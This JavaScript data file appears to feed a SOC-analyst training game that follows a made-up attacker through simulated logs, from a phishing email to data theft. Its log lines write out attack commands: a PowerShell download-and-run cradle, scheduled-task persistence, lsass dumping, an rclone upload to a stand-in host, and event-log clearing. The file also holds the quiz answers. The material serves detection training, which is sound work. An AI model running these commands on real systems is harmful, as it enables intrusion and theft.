/* Log investigation cases: one attacker, followed from a phishing email to data theft.
   All names, domains and IPs are made up. Domains use the reserved .example name, IPs are documentation ranges. */
(function () {
const STORY = {
  title: 'Operation Paper Trail',
  blurb: 'One attacker, four cases. Follow them through Harbor Lane Logistics from a fake invoice to stolen finance files, using only the logs.',
  cast: [
    ['Maya Rivera (mrivera)', 'Accounts payable. Workstation WS-AP-07, 10.20.4.37'],
    ['FS01', 'File server, 10.20.1.10. Holds D:\\Shares\\Finance'],
    ['You', 'SOC analyst on the morning shift, 2026-11-17']
  ]
};

const CASES = [
{
  id: 'c1', title: 'The invoice email', min: 20, tactics: ['Initial Access', 'Execution'],
  alert: 'EDR alert, 09:14:48: powershell.exe started by WINWORD.EXE on WS-AP-07 (user mrivera). Severity: High.',
  brief: 'Office apps starting PowerShell is one of the loudest red flags there is. Your job: work out how it started, what it fetched, and whether to escalate.',
  files: [
    { name: 'email.eml', kind: 'Email headers', lines: [
      'Received: from mail.harb0rlane-billing.example (198.51.100.23)',
      '        by mx1.harborlane.example; Mon, 17 Nov 2026 09:02:11 +0000',
      'Authentication-Results: mx1.harborlane.example;',
      '        spf=pass smtp.mailfrom=harb0rlane-billing.example;',
      '        dkim=none; dmarc=none',
      'From: "Harbor Lane Billing" <billing@harb0rlane-billing.example>',
      'Reply-To: payments.hl@freemail.example',
      'To: mrivera@harborlane.example',
      'Subject: OVERDUE: Invoice 8841 - payment needed today',
      'Date: Mon, 17 Nov 2026 09:02:09 +0000',
      'X-Mailer: PHPMailer 6.9.1',
      'Content-Type: multipart/mixed',
      '',
      'Hi Maya, invoice 8841 is 30 days overdue. Please open the attached',
      'invoice and click "Enable Content" to view the payment details.',
      '',
      'Attachment: Invoice_8841.docm (48 KB)'
    ] },
    { name: 'mail_gateway.log', kind: 'Email gateway', lines: [
      '2026-11-17 08:55:40 action=deliver from=newsletter@shipnews.example to=mrivera@harborlane.example subject="Weekly freight rates" attach=none score=2',
      '2026-11-17 09:02:11 action=deliver from=billing@harb0rlane-billing.example to=mrivera@harborlane.example subject="OVERDUE: Invoice 8841 - payment needed today" attach=Invoice_8841.docm score=41',
      '2026-11-17 09:02:12 action=deliver from=billing@harb0rlane-billing.example to=jchen@harborlane.example subject="OVERDUE: Invoice 8841 - payment needed today" attach=Invoice_8841.docm score=41',
      '2026-11-17 09:05:30 action=deliver from=it@harborlane.example to=all@harborlane.example subject="Patch Tuesday reboot tonight" attach=none score=0'
    ] },
    { name: 'sysmon_WS-AP-07.log', kind: 'Sysmon, workstation', lines: [
      '09:13:55 EventID=1 Image=C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE Parent=explorer.exe User=HARBORLANE\\mrivera',
      '09:14:31 EventID=1 Image=C:\\Program Files\\Microsoft Office\\WINWORD.EXE Parent=OUTLOOK.EXE CommandLine="WINWORD.EXE /n C:\\Users\\mrivera\\AppData\\Local\\Temp\\Invoice_8841.docm"',
      '09:14:48 EventID=1 Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe Parent=WINWORD.EXE CommandLine="powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.23/a.ps1\')"',
      '09:14:49 EventID=3 Image=powershell.exe DestinationIp=198.51.100.23 DestinationPort=80',
      '09:14:52 EventID=11 Image=powershell.exe TargetFilename=C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe',
      '09:14:53 EventID=1 Image=C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe Parent=powershell.exe'
    ] },
    { name: 'proxy.log', kind: 'Web proxy', lines: [
      '09:10:02 10.20.4.37 GET https://outlook.office.example/mail 200 18233',
      '09:14:49 10.20.4.37 GET http://198.51.100.23/a.ps1 200 3120 "WindowsPowerShell/5.1"',
      '09:14:51 10.20.4.37 GET http://198.51.100.23/update.exe 200 284672 "WindowsPowerShell/5.1"',
      '09:15:20 10.20.4.41 GET https://intranet.harborlane.example/ 200 9921'
    ] }
  ],
  steps: [
    { q: 'Open **email.eml**. What domain did the email really come from? Copy it exactly.', file: 'email.eml', kind: 'type',
      accept: ['harb0rlane-billing.example'], mistakes: [[/^harborlane/, 'Look again at the letters. One of them is not an o.'], [/freemail/, 'That\'s the Reply-To, where answers go. Check the From line.']],
      hints: ['Look at the **From:** line, after the @ sign.', 'It looks like harborlane, but there is a zero in it.'],
      why: 'The domain is **harb0rlane-billing.example**, with a zero where the o should be. That\'s a lookalike (typosquat) domain built to pass a quick glance.' },
    { q: 'SPF says **pass**. Does that mean the email is safe?', file: 'email.eml', kind: 'pick',
      o: ['Yes, SPF pass means the sender is trusted', 'No, SPF only proves the server may send for that domain, and the attacker owns that domain', 'No, SPF pass always means spoofing'], a: 1,
      why: 'The attacker registered harb0rlane-billing.example, so of course their server is allowed to send for it. SPF checks the domain, not whether the domain is honest.' },
    { q: 'What is the attachment called?', file: 'email.eml', kind: 'type',
      accept: ['Invoice_8841.docm'], hints: ['It\'s on the last line of the email.', 'Starts with Invoice_ and ends in .docm'],
      why: '**.docm** means a Word file with macros (the m). Real invoices are almost never macro files, and "click Enable Content" is how the macro gets to run.' },
    { q: 'Check **mail_gateway.log**. Which other user got the same email?', file: 'mail_gateway.log', kind: 'type',
      accept: ['jchen', 'jchen@harborlane.example'], hints: ['Find the lines from harb0rlane-billing.', 'Look at the to= field on the second one.'],
      why: '**jchen** got it too. Always scope: one phish usually lands in several inboxes. Their machine needs checking as well.' },
    { q: 'In **sysmon_WS-AP-07.log**, which program started PowerShell? Give the file name.', file: 'sysmon_WS-AP-07.log', kind: 'type',
      accept: ['WINWORD.EXE', 'winword', 'word', 'microsoft word'], hints: ['Find the line where Image ends in powershell.exe.', 'Look at Parent= on that line.'],
      why: '**WINWORD.EXE**. Word opening a document is normal, but Word starting PowerShell means the macro ran code.' },
    { q: 'What IP address did PowerShell download its script from?', file: 'sysmon_WS-AP-07.log', kind: 'type',
      accept: ['198.51.100.23'], hints: ['It\'s inside the DownloadString( ... ) part.', 'It\'s also in proxy.log with a .ps1 file.'],
      why: '**198.51.100.23**, the same IP that sent the email. One IP, two jobs: mail server and malware host. That goes straight into your IoC list.' },
    { q: 'The script then downloaded a program and ran it. What is the file called?', file: 'proxy.log', kind: 'type',
      accept: ['update.exe'], hints: ['Look at the second request to 198.51.100.23 in proxy.log.', 'It ends in .exe'],
      why: '**update.exe**, saved in AppData\\Roaming\\upd. A harmless-sounding name in a user folder is a classic place to hide.' },
    { q: 'Time to decide. Which case note is right?', kind: 'pick', report: true,
      o: ['False positive. Users open invoices every day. Close it.', 'True positive. Phishing email from lookalike domain harb0rlane-billing.example delivered Invoice_8841.docm to mrivera and jchen. Macro started PowerShell, which downloaded update.exe from 198.51.100.23 and ran it on WS-AP-07. Escalate, isolate WS-AP-07, block the domain and IP, check jchen.', 'True positive, but low priority, because nothing left the network.'], a: 1,
      why: 'Code ran on a workstation from an attacker\'s server. That is a confirmed compromise, so escalate and contain. A good note names the who, what, when, where and IoCs, then gives next steps.' }
  ],
  debrief: { summary: 'A lookalike invoice email got a macro to run, and the macro pulled down and launched update.exe.',
    iocs: ['harb0rlane-billing.example', '198.51.100.23', 'Invoice_8841.docm', 'update.exe'],
    mitre: [['T1566.001', 'Spearphishing attachment'], ['T1204.002', 'User execution: malicious file'], ['T1059.001', 'PowerShell'], ['T1105', 'Ingress tool transfer']] }
},
{
  id: 'c2', title: 'Settling in', min: 20, tactics: ['Persistence', 'Command and Control', 'Discovery'],
  alert: 'Tier 2 asks you to check what update.exe did next on WS-AP-07 before they isolate it.',
  brief: 'Once an attacker is in, they want three things: a way to survive a reboot, a line home, and a map of the network. Find all three.',
  files: [
    { name: 'sysmon_WS-AP-07.log', kind: 'Sysmon, workstation', lines: [
      '09:14:53 EventID=1 Image=C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe Parent=powershell.exe',
      '09:16:40 EventID=1 Image=C:\\Windows\\System32\\schtasks.exe Parent=update.exe CommandLine="schtasks /create /tn \\"OneDrive Sync Helper\\" /tr C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe /sc onlogon"',
      '09:21:01 EventID=1 Image=C:\\Windows\\System32\\cmd.exe Parent=update.exe',
      '09:21:05 EventID=1 Image=C:\\Windows\\System32\\whoami.exe Parent=cmd.exe CommandLine="whoami /all"',
      '09:21:19 EventID=1 Image=C:\\Windows\\System32\\net.exe Parent=cmd.exe CommandLine="net group \\"Domain Admins\\" /domain"',
      '09:21:44 EventID=1 Image=C:\\Windows\\System32\\nltest.exe Parent=cmd.exe CommandLine="nltest /dclist:harborlane.local"',
      '09:22:10 EventID=1 Image=C:\\Windows\\System32\\net.exe Parent=cmd.exe CommandLine="net view \\\\FS01"'
    ] },
    { name: 'security_WS-AP-07.log', kind: 'Windows Security', lines: [
      '09:16:40 EventID=4698 Subject=HARBORLANE\\mrivera TaskName="\\OneDrive Sync Helper" Action=C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe Trigger=AtLogon',
      '09:30:00 EventID=4624 LogonType=7 Account=mrivera'
    ] },
    { name: 'firewall.log', kind: 'Firewall, outbound', lines: [
      '09:15:02 ALLOW TCP 10.20.4.37:51811 -> 203.0.113.77:443 bytes_out=412 bytes_in=230',
      '09:15:30 ALLOW TCP 10.20.4.41:52002 -> 192.0.2.10:443 bytes_out=8233 bytes_in=120334',
      '09:16:02 ALLOW TCP 10.20.4.37:51814 -> 203.0.113.77:443 bytes_out=409 bytes_in=230',
      '09:17:02 ALLOW TCP 10.20.4.37:51820 -> 203.0.113.77:443 bytes_out=414 bytes_in=230',
      '09:17:40 ALLOW TCP 10.20.4.37:51829 -> 192.0.2.10:443 bytes_out=5120 bytes_in=90211',
      '09:18:02 ALLOW TCP 10.20.4.37:51833 -> 203.0.113.77:443 bytes_out=411 bytes_in=230',
      '09:19:02 ALLOW TCP 10.20.4.37:51840 -> 203.0.113.77:443 bytes_out=410 bytes_in=230',
      '09:20:02 ALLOW TCP 10.20.4.37:51848 -> 203.0.113.77:443 bytes_out=412 bytes_in=1830',
      '09:21:02 ALLOW TCP 10.20.4.37:51855 -> 203.0.113.77:443 bytes_out=3904 bytes_in=230'
    ] }
  ],
  steps: [
    { q: 'update.exe set itself up to run again after a reboot. What is the scheduled task called?', file: 'security_WS-AP-07.log', kind: 'type',
      accept: ['OneDrive Sync Helper', '\\OneDrive Sync Helper'], hints: ['Event ID 4698 means a scheduled task was created.', 'Look at TaskName= on that line.'],
      why: '**OneDrive Sync Helper**. It runs update.exe every time Maya logs on. That\'s persistence.' },
    { q: 'Why would an attacker pick that name?', kind: 'pick',
      o: ['OneDrive needs a scheduled task to work', 'It sounds like normal Microsoft software, so people skim past it', 'Task names have to match a real program'], a: 1,
      why: 'Blending in. Attackers name things after real software so a busy admin scrolling a task list doesn\'t stop.' },
    { q: 'In **firewall.log**, WS-AP-07 keeps talking to one outside IP. Which one?', file: 'firewall.log', kind: 'type',
      accept: ['203.0.113.77'], hints: ['WS-AP-07 is 10.20.4.37. Filter for it.', 'Which destination appears again and again with tiny byte counts?'],
      why: '**203.0.113.77**. Small, regular check-ins to the same address are called beaconing: the malware asking its C2 (command and control) server "any orders?"' },
    { q: 'How many seconds apart are those check-ins?', file: 'firewall.log', kind: 'type',
      accept: ['60', '60 seconds', '1 minute', 'one minute', '60s'], hints: ['Look at the times of the 203.0.113.77 lines.', '09:15:02, 09:16:02, 09:17:02 ...'],
      why: 'Every **60 seconds**, like clockwork. Humans browsing are messy. Machines beaconing are regular. That rhythm is how you spot C2 in a sea of HTTPS.' },
    { q: 'At 09:21:02 the outbound bytes jump to 3904. What was happening on the host at that moment?', file: 'sysmon_WS-AP-07.log', kind: 'pick',
      o: ['Windows Update', 'The attacker had just opened cmd.exe and started running commands', 'Maya was sending an email'], a: 1,
      why: 'At 09:21:01 update.exe opened **cmd.exe**, and the discovery commands follow. A bigger beacon right then is the attacker sending orders and receiving answers.' },
    { q: 'Which Active Directory group did the attacker look up?', file: 'sysmon_WS-AP-07.log', kind: 'type',
      accept: ['Domain Admins'], hints: ['Find the net.exe line.', 'It\'s in quotes after net group.'],
      why: '**Domain Admins**. Attackers want to know whose account would give them the whole network.' },
    { q: 'whoami, net group, nltest and net view all belong to which ATT&CK tactic?', kind: 'pick',
      o: ['Discovery (TA0007)', 'Exfiltration (TA0010)', 'Impact (TA0040)'], a: 0,
      why: '**Discovery**: learning who they are, who matters and what servers exist. Note the last one: they\'re eyeing **FS01**, the file server.' },
    { q: 'Which case note is best?', kind: 'pick', report: true,
      o: ['update.exe created scheduled task "OneDrive Sync Helper" (persistence, 4698 at 09:16:40), beacons every 60s to C2 203.0.113.77:443, and ran discovery (whoami, net group "Domain Admins", nltest, net view \\\\FS01). Attacker is hands-on and targeting FS01. Add 203.0.113.77 to blocks, remove the task, watch FS01.', 'Some odd network traffic seen. Monitoring.', 'User ran whoami, which is normal admin behaviour. Close.'], a: 0,
      why: 'Specific, timed, with IoCs and a clear next step. "Monitoring" with no detail helps nobody on the next shift.' }
  ],
  debrief: { summary: 'The malware made itself permanent, phoned home every minute, and started mapping the network toward the file server.',
    iocs: ['OneDrive Sync Helper', '203.0.113.77'],
    mitre: [['T1053.005', 'Scheduled task'], ['T1071.001', 'C2 over web protocols'], ['T1033', 'System owner/user discovery'], ['T1087.002', 'Account discovery: domain account']] }
},
{
  id: 'c3', title: 'Keys to the kingdom', min: 25, tactics: ['Credential Access', 'Lateral Movement', 'Persistence'],
  alert: 'Alert, 10:12:58: new member added to local Administrators on FS01. Severity: High.',
  brief: 'A new admin on the file server, an hour after the phish. Work backwards: how did the attacker get from Maya\'s laptop to FS01, and whose keys did they use?',
  files: [
    { name: 'sysmon_WS-AP-07.log', kind: 'Sysmon, workstation', lines: [
      '10:01:50 EventID=1 Image=C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe Parent=svchost.exe',
      '10:02:11 EventID=10 SourceImage=C:\\Users\\mrivera\\AppData\\Roaming\\upd\\update.exe TargetImage=C:\\Windows\\System32\\lsass.exe GrantedAccess=0x1010',
      '10:02:12 EventID=11 Image=update.exe TargetFilename=C:\\Users\\mrivera\\AppData\\Local\\Temp\\l.dmp',
      '10:08:57 EventID=3 Image=mstsc.exe DestinationIp=10.20.1.10 DestinationPort=3389'
    ] },
    { name: 'security_FS01.log', kind: 'Windows Security, file server', lines: [
      '09:58:12 EventID=4624 LogonType=3 Account=svc_backup Source=10.20.1.5',
      '10:09:30 EventID=4625 LogonType=10 Account=administrator Source=10.20.4.37 Status=0xC000006A',
      '10:09:41 EventID=4624 LogonType=10 Account=svc_backup Source=10.20.4.37',
      '10:09:41 EventID=4672 Account=svc_backup Privileges=SeBackupPrivilege,SeDebugPrivilege',
      '10:12:40 EventID=4720 Subject=svc_backup NewAccount=helpdesk_tmp',
      '10:12:58 EventID=4732 Subject=svc_backup Member=helpdesk_tmp Group=Administrators',
      '10:15:03 EventID=4624 LogonType=10 Account=helpdesk_tmp Source=10.20.4.37'
    ] }
  ],
  steps: [
    { q: 'At 10:02:11 update.exe opened another process\'s memory. Which process?', file: 'sysmon_WS-AP-07.log', kind: 'type',
      accept: ['lsass.exe', 'lsass'], hints: ['Sysmon Event ID 10 is process access.', 'Look at TargetImage='],
      why: '**lsass.exe** holds logged-in users\' credentials in memory. Right after, a file called l.dmp appears: a memory dump to pull passwords and hashes from.' },
    { q: 'Why does that matter so much?', kind: 'pick',
      o: ['lsass.exe is a game the user installed', 'It stores credentials, so dumping it can give the attacker other people\'s passwords or hashes', 'It controls the screen saver'], a: 1,
      why: 'Credential dumping turns one compromised user into many. Any admin or service account that had logged on to that laptop is now at risk.' },
    { q: 'In **security_FS01.log**, which account did the attacker successfully log on to FS01 with from 10.20.4.37?', file: 'security_FS01.log', kind: 'type',
      accept: ['svc_backup'], mistakes: [[/^administrator$/, 'That one failed (4625). Find the 4624 from 10.20.4.37.'], [/helpdesk/, 'That comes later. Which account got them in first?']],
      hints: ['4624 is a successful logon. 10.20.4.37 is Maya\'s laptop.', 'Look at 10:09:41.'],
      why: '**svc_backup**, a service account. Its 09:58 logon from 10.20.1.5 (the backup server) is normal. The 10:09 one from Maya\'s laptop is not.' },
    { q: 'What logon type did they use, and what does it mean?', file: 'security_FS01.log', kind: 'pick',
      o: ['Type 3, a file share', 'Type 10, Remote Desktop (RDP)', 'Type 5, a service starting'], a: 1,
      why: '**LogonType=10** is RDP, which matches the mstsc.exe connection to port 3389 on the laptop. A backup service account should never RDP from a finance user\'s laptop.' },
    { q: 'What new account did they create on FS01?', file: 'security_FS01.log', kind: 'type',
      accept: ['helpdesk_tmp'], hints: ['Event ID 4720 means a user account was created.', 'Look at NewAccount='],
      why: '**helpdesk_tmp**. A spare admin account is a backup way in if svc_backup\'s password gets changed.' },
    { q: 'Which event ID shows that account being added to Administrators?', file: 'security_FS01.log', kind: 'type',
      accept: ['4732'], hints: ['It\'s the line with Group=Administrators.', 'It\'s the "member added to a local group" event.'],
      why: '**4732**: member added to a security-enabled local group. This is the event that fired the alert.' },
    { q: 'Which case note is best?', kind: 'pick', report: true,
      o: ['Admin account created on FS01. Probably IT. Ask the helpdesk.', 'update.exe dumped lsass on WS-AP-07 (Sysmon 10, 10:02:11). Stolen svc_backup creds used to RDP (type 10) from 10.20.4.37 to FS01 at 10:09:41. Attacker created helpdesk_tmp (4720) and added it to Administrators (4732). Escalate: reset svc_backup and every account that logged on to WS-AP-07, disable helpdesk_tmp, isolate both hosts.', 'Failed logon for administrator on FS01. Brute force. Block 10.20.4.37.'], a: 1,
      why: 'It joins the dots across two hosts and says which credentials to reset. That\'s the part responders need most.' }
  ],
  debrief: { summary: 'The attacker dumped credentials, used a service account to RDP to the file server, and left themselves a spare admin account.',
    iocs: ['l.dmp', 'svc_backup (compromised)', 'helpdesk_tmp'],
    mitre: [['T1003.001', 'LSASS memory'], ['T1078', 'Valid accounts'], ['T1021.001', 'Remote services: RDP'], ['T1136.001', 'Create account: local account']] }
},
{
  id: 'c4', title: 'The data walks out', min: 25, tactics: ['Collection', 'Exfiltration', 'Defense Evasion'],
  alert: 'Alert, 11:02:07: Security event log cleared on FS01. Severity: Critical.',
  brief: 'Someone just wiped the security log on the file server. People clear logs when they\'re finished and want to hide what they took. Find out what left, how much, and where to.',
  files: [
    { name: 'sysmon_FS01.log', kind: 'Sysmon, file server', lines: [
      '10:31:15 EventID=1 User=FS01\\helpdesk_tmp Image=C:\\ProgramData\\bk\\7z.exe CommandLine="7z.exe a -pW1nter! C:\\ProgramData\\bk\\fin.7z D:\\Shares\\Finance\\*"',
      '10:43:02 EventID=11 Image=7z.exe TargetFilename=C:\\ProgramData\\bk\\fin.7z',
      '10:44:10 EventID=1 User=FS01\\helpdesk_tmp Image=C:\\ProgramData\\bk\\rclone.exe CommandLine="rclone.exe copy C:\\ProgramData\\bk\\fin.7z drop:archive --transfers 8"',
      '10:44:11 EventID=22 Image=rclone.exe QueryName=upload.filedrop.example',
      '11:02:05 EventID=1 User=FS01\\helpdesk_tmp Image=C:\\Windows\\System32\\wevtutil.exe CommandLine="wevtutil cl Security"'
    ] },
    { name: 'firewall.log', kind: 'Firewall, outbound', lines: [
      '10:20:15 ALLOW TCP 10.20.1.10:50110 -> 192.0.2.10:443 bytes_out=20480 bytes_in=81920',
      '10:44:12 ALLOW TCP 10.20.1.10:50201 -> 192.0.2.140:443 bytes_out=1.1GB bytes_in=2MB',
      '10:44:12 ALLOW TCP 10.20.1.10:50202 -> 192.0.2.140:443 bytes_out=1.0GB bytes_in=2MB',
      '10:44:13 ALLOW TCP 10.20.1.10:50203 -> 192.0.2.140:443 bytes_out=1.1GB bytes_in=2MB',
      '10:44:13 ALLOW TCP 10.20.1.10:50204 -> 192.0.2.140:443 bytes_out=1.0GB bytes_in=2MB'
    ] },
    { name: 'dns.log', kind: 'DNS', lines: [
      '10:20:14 10.20.1.10 query=update.microsoft.example answer=192.0.2.10',
      '10:44:11 10.20.1.10 query=upload.filedrop.example answer=192.0.2.140'
    ] },
    { name: 'security_FS01.log', kind: 'Windows Security, file server', lines: [
      '11:02:07 EventID=1102 Subject=helpdesk_tmp Message="The audit log was cleared."'
    ] }
  ],
  steps: [
    { q: 'Which tool packed the files into one archive?', file: 'sysmon_FS01.log', kind: 'type',
      accept: ['7z.exe', '7z', '7-zip', '7zip'], hints: ['Look at the first line.', 'The archive ends in .7z'],
      why: '**7z.exe** (7-Zip), copied into C:\\ProgramData\\bk. Note the **-p** switch: the archive is password-protected, so a DLP scanner can\'t see inside it.' },
    { q: 'Which share folder did they archive?', file: 'sysmon_FS01.log', kind: 'type',
      accept: ['Finance', 'D:\\Shares\\Finance', 'D:\\Shares\\Finance\\*'], hints: ['It\'s the last part of the 7z command.', 'D:\\Shares\\...'],
      why: 'The whole **Finance** share. Staging data in one archive before sending it out is called collection.' },
    { q: 'Which program uploaded the archive?', file: 'sysmon_FS01.log', kind: 'type',
      accept: ['rclone.exe', 'rclone'], hints: ['Look at 10:44:10.', 'It\'s a real tool for syncing files to cloud storage.'],
      why: '**rclone**, a legitimate cloud-sync tool that ransomware crews love for stealing data. A real tool used for harm is called living off the land.' },
    { q: 'What domain did the data go to?', file: 'dns.log', kind: 'type',
      accept: ['upload.filedrop.example', 'filedrop.example'], hints: ['Check dns.log, or the Sysmon Event ID 22 line.', 'It resolved to 192.0.2.140.'],
      why: '**upload.filedrop.example**, which resolved to 192.0.2.140. DNS logs tie the IP in the firewall to a name you can block and report.' },
    { q: 'Add up bytes_out to 192.0.2.140. Roughly how much left the network?', file: 'firewall.log', kind: 'pick',
      o: ['About 2 MB', 'About 4.2 GB', 'About 20 KB'], a: 1,
      why: '1.1 + 1.0 + 1.1 + 1.0 = **4.2 GB** out, with only 2 MB back on each connection. Lots out, little in is the shape of exfiltration. The 4 parallel streams match rclone\'s --transfers 8.' },
    { q: 'Which event ID proves the security log was cleared?', file: 'security_FS01.log', kind: 'type',
      accept: ['1102'], hints: ['Look in security_FS01.log.', 'It\'s the very last thing a log records about itself.'],
      why: '**1102**. Clearing the log writes this event, so the attempt to hide leaves its own fingerprint. Sysmon and the firewall kept their copies anyway, which is why you forward logs to a SIEM.' },
    { q: 'Put the attack in order. Which timeline is right?', kind: 'pick',
      o: ['Phish → lsass dump → scheduled task → RDP to FS01 → archive → upload → log cleared', 'Phish → scheduled task and C2 → discovery → lsass dump → RDP to FS01 with svc_backup → helpdesk_tmp created → archive Finance → upload to filedrop → log cleared', 'RDP to FS01 → phish → upload → archive → log cleared'], a: 1,
      why: 'That\'s the full kill chain across all four cases: initial access, persistence and C2, discovery, credential access, lateral movement, persistence again, collection, exfiltration, defense evasion.' },
    { q: 'Final report. Which one would you send?', kind: 'pick', report: true,
      o: ['Data breach. Finance data stolen. Escalating.', 'Confirmed breach. On 2026-11-17 a phishing email (harb0rlane-billing.example) led to malware on WS-AP-07, credential theft, and RDP to FS01 with svc_backup. From FS01 the attacker (helpdesk_tmp) archived D:\\Shares\\Finance with 7-Zip (password-protected) and uploaded ~4.2 GB via rclone to upload.filedrop.example (192.0.2.140) between 10:44 and 11:00, then cleared the Security log (1102). Escalate to incident response and legal/privacy, block IoCs, reset credentials, preserve FS01 and WS-AP-07 for forensics.', 'Log cleared on FS01 by an admin. Ask why.'], a: 1,
      why: 'It tells the story end to end with times, accounts, IoCs and impact, then says who needs to know. Data theft usually has legal reporting deadlines, so flagging legal/privacy early matters.' }
  ],
  debrief: { summary: 'The attacker zipped up the Finance share, pushed 4.2 GB to a file-sharing site with rclone, and tried to cover their tracks.',
    iocs: ['C:\\ProgramData\\bk\\', 'rclone.exe', 'upload.filedrop.example', '192.0.2.140'],
    mitre: [['T1560.001', 'Archive via utility'], ['T1567.002', 'Exfiltration to cloud storage'], ['T1070.001', 'Clear Windows event logs']] }
}
];
window.COACH.CASES = CASES;
window.COACH.STORY = STORY;
})();
